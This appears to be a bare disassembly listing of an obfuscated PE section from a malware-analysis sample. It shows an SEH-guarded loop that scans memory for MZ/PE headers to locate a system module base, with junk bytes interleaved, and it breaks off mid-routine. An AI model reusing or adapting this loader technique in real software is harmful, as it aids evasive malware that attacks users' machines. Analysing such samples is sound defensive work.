
var/t1490/stage3-analysis.pe:	file format coff-i386

Disassembly of section .window:

21159831 <.window>:
21159831: b8 21 21 69 48               	movl	$0x48692121, %eax       # imm = 0x48692121
21159836: ba 00 80 05 f0               	movl	$0xf0058000, %edx       # imm = 0xF0058000
2115983b: 81 ea 00 00 00 f0            	subl	$0xf0000000, %edx       # imm = 0xF0000000
21159841: 8d 85 7b 19 06 11            	leal	0x1106197b(%ebp), %eax
21159847: 50                           	pushl	%eax
21159848: 64 ff 35 00 00 00 00         	pushl	%fs:0x0
2115984f: 64 89 25 00 00 00 00         	movl	%esp, %fs:0x0
21159856: e8 00 00 00 00               	calll	0x2115985b <.window+0x2a>
2115985b: 58                           	popl	%eax
2115985c: 8a f8                        	movb	%al, %bh
2115985e: e8 0e 00 00 00               	calll	0x21159871 <.window+0x40>
21159863: 7a 91                        	jp	0x211597f6
21159865: e6 4d                        	outb	%al, $0x4d
21159867: 00 b7 07 98 81 d4            	addb	%dh, -0x2b7e67f9(%edi)
2115986d: dc 08                        	fmull	(%eax)
2115986f: 89 46 e9                     	movl	%eax, -0x17(%esi)
21159872: 0f 00 00                     	sldtw	(%eax)
21159875: 00 57 a6                     	addb	%dl, -0x5a(%edi)
21159878: b7 06                        	movb	$0x6, %bh
2115987a: d4 f0                        	aam	$-0x10
2115987c: 2e 03 ba 2d 00 cc f5         	addl	%cs:-0xa33ffd3(%edx), %edi
21159883: 54                           	pushl	%esp
21159884: bf 5b 29 d0 8b               	movl	$0x8bd0295b, %edi       # imm = 0x8BD0295B
21159889: df 25 00 f0 ff ff            	fbld	-0x1000
2115988f: f5                           	cmc
21159890: 66 bb b4 44                  	movw	$0x44b4, %bx            # imm = 0x44B4
21159894: 89 d1                        	movl	%edx, %ecx
21159896: 31 ff                        	xorl	%edi, %edi
21159898: 66 81 38 4d 5a               	cmpw	$0x5a4d, (%eax)         # imm = 0x5A4D
2115989d: 75 0e                        	jne	0x211598ad <.window+0x7c>
2115989f: 0f b7 50 3c                  	movzwl	0x3c(%eax), %edx
211598a3: 01 c2                        	addl	%eax, %edx
211598a5: 81 3a 50 45 00 00            	cmpl	$0x4550, (%edx)         # imm = 0x4550
211598ab: 74 08                        	je	0x211598b5 <.window+0x84>
211598ad: 2d 00 10 00 00               	subl	$0x1000, %eax           # imm = 0x1000
211598b2: 47                           	incl	%edi
211598b3: eb e3                        	jmp	0x21159898 <.window+0x67>
211598b5: 64 8f 05 00 00 00 00         	popl	%fs:0x0
211598bc: 83 c4 04                     	addl	$0x4, %esp
211598bf: 8d 95 8e 19 06 11            	leal	0x1106198e(%ebp), %edx
211598c5: 52                           	pushl	%edx
211598c6: 64 ff 35 00 00 00 00         	pushl	%fs:0x0
211598cd: 64 89 25 00 00 00 00         	movl	%esp, %fs:0x0
211598d4: 89 c2                        	movl	%eax, %edx
211598d6: 01 c8                        	addl	%ecx, %eax
211598d8: 2d 00 10 00 00               	subl	$0x1000, %eax           # imm = 0x1000
211598dd: be 01 00 00 00               	movl	$0x1, %esi
211598e2: 85 f6                        	testl	%esi, %esi
211598e4: 74 2c                        	je	0x21159912 <.window+0xe1>
211598e6: be 6d 70 05 00               	movl	$0x5706d, %esi          # imm = 0x5706D
211598eb: 85 f6                        	testl	%esi, %esi
211598ed: 75 0b                        	jne	0x211598fa <.window+0xc9>
211598ef: 8b 72 3c                     	movl	0x3c(%edx), %esi
211598f2: 01 d6                        	addl	%edx, %esi
211598f4: 8b b6 80 00 00 00            	movl	0x80(%esi), %esi
211598fa: 01 d6                        	addl	%edx, %esi
211598fc: 8b 76 10                     	movl	0x10(%esi), %esi
211598ff: 01 d6                        	addl	%edx, %esi
21159901: 89 f1                        	movl	%esi, %ecx
21159903: 83 c1 08                     	addl	$0x8, %ecx
21159906: 89 8d 05 16 06 11            	movl	%ecx, 0x11061605(%ebp)
2115990c: 8b 36                        	movl	(%esi), %esi
2115990e: 89 f1                        	movl	%esi, %ecx
21159910: eb 0c                        	jmp	0x2115991e <.window+0xed>
21159912: 8d 70 0c                     	leal	0xc(%eax), %esi
21159915: 89 b5 05 16 06 11            	movl	%esi, 0x11061605(%ebp)
2115991b: 8b 70 04                     	movl	0x4(%eax), %esi
2115991e: 81 e6 00 00 ff ff            	andl	$0xffff0000, %esi       # imm = 0xFFFF0000
21159924: 81 fe 00 00 00 80            	cmpl	$0x80000000, %esi       # imm = 0x80000000
2115992a: 76 31                        	jbe	0x2115995d <.window+0x12c>
2115992c: be 01 00 00 00               	movl	$0x1, %esi
21159931: 85 f6                        	testl	%esi, %esi
21159933: 74 25                        	je	0x2115995a <.window+0x129>
21159935: 89 ce                        	movl	%ecx, %esi
21159937: 81 fe 00 00 f0 bf            	cmpl	$0xbff00000, %esi       # imm = 0xBFF00000
2115993d: 72 10                        	jb	0x2115994f <.window+0x11e>
2115993f: 81 fe 00 00 ff bf            	cmpl	$0xbfff0000, %esi       # imm = 0xBFFF0000
21159945: 77 08                        	ja	0x2115994f <.window+0x11e>
21159947: 81 e6 00 00 ff ff            	andl	$0xffff0000, %esi       # imm = 0xFFFF0000
2115994d: eb 09                        	jmp	0x21159958 <.window+0x127>
2115994f: 8b 76 01                     	movl	0x1(%esi), %esi
21159952: 81 e6 00 00 ff ff            	andl	$0xffff0000, %esi       # imm = 0xFFFF0000
21159958: eb 03                        	jmp	0x2115995d <.window+0x12c>
2115995a: 8b 70 1c                     	movl	0x1c(%eax), %esi
2115995d: 31 c0                        	xorl	%eax, %eax
2115995f: 83 f8 32                     	cmpl	$0x32, %eax
21159962: 74 1f                        	je	0x21159983 <.window+0x152>
21159964: 66 81 3e 4d 5a               	cmpw	$0x5a4d, (%esi)         # imm = 0x5A4D
21159969: 74 09                        	je	0x21159974 <.window+0x143>
2115996b: 81 ee 00 00 01 00            	subl	$0x10000, %esi          # imm = 0x10000
21159971: 40                           	incl	%eax
21159972: eb eb                        	jmp	0x2115995f <.window+0x12e>
21159974: 8b 7e 3c                     	movl	0x3c(%esi), %edi
21159977: 01 f7                        	addl	%esi, %edi
21159979: 81 3f 50 45 00 00            	cmpl	$0x4550, (%edi)         # imm = 0x4550
2115997f: 74 44                        	je	0x211599c5 <.window+0x194>
21159981: eb e8                        	jmp	0x2115996b <.window+0x13a>
21159983: 64 8f 05 00 00 00 00         	popl	%fs:0x0
2115998a: 83 c4 04                     	addl	$0x4, %esp
2115998d: 61                           	popal
2115998e: c3                           	retl
2115998f: 51                           	pushl	%ecx
21159990: 8b 4c 24 10                  	movl	0x10(%esp), %ecx
21159994: 81 a9 b0 00 00 00 00 10 00 00	subl	$0x1000, 0xb0(%ecx)     # imm = 0x1000
2115999e: 59                           	popl	%ecx
2115999f: 31 c0                        	xorl	%eax, %eax
211599a1: c3                           	retl
211599a2: 51                           	pushl	%ecx
211599a3: 8b 4c 24 10                  	movl	0x10(%esp), %ecx
211599a7: 55                           	pushl	%ebp
211599a8: e8 00 00 00 00               	calll	0x211599ad <.window+0x17c>
211599ad: 5d                           	popl	%ebp
211599ae: 81 ed 99 19 06 11            	subl	$0x11061999, %ebp       # imm = 0x11061999
211599b4: 8d 85 57 19 06 11            	leal	0x11061957(%ebp), %eax
211599ba: 89 81 b8 00 00 00            	movl	%eax, 0xb8(%ecx)
211599c0: 5d                           	popl	%ebp
211599c1: 59                           	popl	%ecx
211599c2: 31 c0                        	xorl	%eax, %eax
211599c4: c3                           	retl
211599c5: 96                           	xchgl	%esi, %eax
211599c6: 64 8f 05 00 00 00 00         	popl	%fs:0x0
211599cd: 83 c4 04                     	addl	$0x4, %esp
211599d0: 60                           	pushal
211599d1: 0f b7 cf                     	movzwl	%di, %ecx
211599d4: 0f 80 11 00 00 00            	jo	0x211599eb <.window+0x1ba>
211599da: e9 0c 00 00 00               	jmp	0x211599eb <.window+0x1ba>
211599df: 2f                           	das
211599e0: a3 52 8f 1c 90               	movl	%eax, 0x901c8f52
211599e5: 4a                           	decl	%edx
211599e6: ef                           	outl	%eax, %dx
211599e7: d4 57                        	aam	$0x57
211599e9: a6                           	cmpsb	%es:(%edi), (%esi)
211599ea: fc                           	cld
211599eb: 61                           	popal
211599ec: 0f 88 02 00 00 00            	js	0x211599f4 <.window+0x1c3>
211599f2: 8b de                        	movl	%esi, %ebx
211599f4: 66 8c d9                     	movw	%ds, %cx
211599f7: e9 08 00 00 00               	jmp	0x21159a04 <.window+0x1d3>
211599fc: 32 d0                        	xorb	%al, %dl
211599fe: 83 da 16                     	sbbl	$0x16, %edx
21159a01: de e9                        	fsubrp	%st, %st(1)
21159a03: 76 80                        	jbe	0x21159985 <.window+0x154>
21159a05: e1 04                        	loope	0x21159a0b <.window+0x1da>
21159a07: 80 c7 48                     	addb	$0x48, %bh
21159a0a: 84 c9                        	testb	%cl, %cl
21159a0c: 0f 85 20 00 00 00            	jne	0x21159a32 <.window+0x201>
21159a12: c7 85 b9 11 06 11 01 00 00 00	movl	$0x1, 0x110611b9(%ebp)
21159a1c: 0f b7 da                     	movzwl	%dx, %ebx
21159a1f: e9 46 00 00 00               	jmp	0x21159a6a <.window+0x239>
21159a24: 56                           	pushl	%esi
21159a25: 0f 89 06 00 00 00            	jns	0x21159a31 <.window+0x200>
21159a2b: 0f 82 00 00 00 00            	jb	0x21159a31 <.window+0x200>
